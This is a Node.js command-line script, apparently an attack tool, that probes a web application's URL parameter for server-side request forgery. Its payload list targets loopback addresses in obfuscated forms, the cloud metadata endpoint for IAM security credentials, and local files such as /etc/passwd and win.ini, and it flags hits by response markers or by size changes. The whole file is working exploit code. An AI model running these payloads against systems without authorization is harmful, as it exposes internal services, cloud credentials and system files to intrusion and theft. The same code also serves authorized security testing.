#!/usr/bin/env node
import { installWebAuth } from "./_web_auth.mjs";
installWebAuth();
// web_ssrf_scan.mjs — SSRF 探测（内网地址/云元数据/file:// 替换参数并比对响应）
// 用法: node tools/attacks/web_ssrf_scan.mjs "http://target/fetch?url=http://example.com" [--param url] [--json]
const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";

function parseArgs(argv) {
  const o = { url: "", param: "", json: false, timeoutMs: 10000 };
  const a = argv.slice(2);
  for (let i = 0; i < a.length; i += 1) {
    const t = a[i];
    if (t === "--param") o.param = a[++i] || "";
    else if (t === "--json") o.json = true;
    else if (t === "--timeout") o.timeoutMs = Number(a[++i]) || 10000;
    else if (!t.startsWith("--") && !o.url) o.url = t;
  }
  return o;
}
const args = parseArgs(process.argv);
if (!args.url) {
  console.error("用法: node tools/attacks/web_ssrf_scan.mjs <url-with-query> [--param name] [--json]");
  process.exit(2);
}
let base;
try { base = new URL(args.url); } catch { console.error("invalid url"); process.exit(2); }
const param = args.param || [...base.searchParams.keys()][0] || "url";

async function fetchText(url) {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), args.timeoutMs);
  try {
    const res = await fetch(url, { headers: { "user-agent": UA }, redirect: "manual", signal: ctl.signal });
    const text = await res.text();
    return { ok: true, status: res.status, len: text.length, text };
  } catch (e) {
    return { ok: false, status: 0, len: 0, text: "", error: String((e && e.message) || e) };
  } finally {
    clearTimeout(timer);
  }
}

const payloads = [
  "http://127.0.0.1:80/",
  "http://127.0.0.1:8080/",
  "http://localhost/",
  "http://169.254.169.254/latest/meta-data/",
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
  "http://[::1]/",
  "http://0x7f000001/",
  "http://2130706433/",
  "file:///etc/passwd",
  "file:///C:/Windows/win.ini",
];
const markers = [/root:x:0:0:/, /ami-id|iam\/security-credentials|meta-data/i, /\[fonts\]/i, /localhost|127\.0\.0\.1/i];

const baseline = await fetchText(base.toString());
const findings = [];
const details = [];
for (const pl of payloads) {
  const u = new URL(base.toString());
  u.searchParams.set(param, pl);
  const r = await fetchText(u.toString());
  const hit = markers.find((re) => re.test(r.text) && !re.test(baseline.text));
  const lenBig = r.ok && baseline.ok && Math.abs(r.len - baseline.len) > Math.max(120, baseline.len * 0.5) && r.status !== baseline.status;
  details.push({ payload: pl, status: r.status, len: r.len, marker: hit ? String(hit) : null });
  if (hit) {
    findings.push({ type: "ssrf-marker", payload: pl, status: r.status, len: r.len, evidence: (r.text.match(hit) || [])[0] });
    if (!args.json) console.log(`SSRF-FOUND ${pl} -> status=${r.status} len=${r.len} marker=${hit}`);
  } else if (lenBig) {
    findings.push({ type: "ssrf-length-diff", payload: pl, status: r.status, len: r.len, baselineLen: baseline.len });
    if (!args.json) console.log(`SSRF? ${pl} -> status=${r.status} len=${r.len} (baseline ${baseline.status}/${baseline.len})`);
  }
}
const report = { target: args.url, param, baseline: { status: baseline.status, len: baseline.len }, verdict: findings.length ? "ssrf-suspect" : "no-finding", findings, details };
if (args.json) console.log(JSON.stringify(report, null, 2));
else console.log(`SSRF-SCAN-DONE tested=${payloads.length} findings=${findings.length}`);
process.exit(findings.length ? 0 : 1);
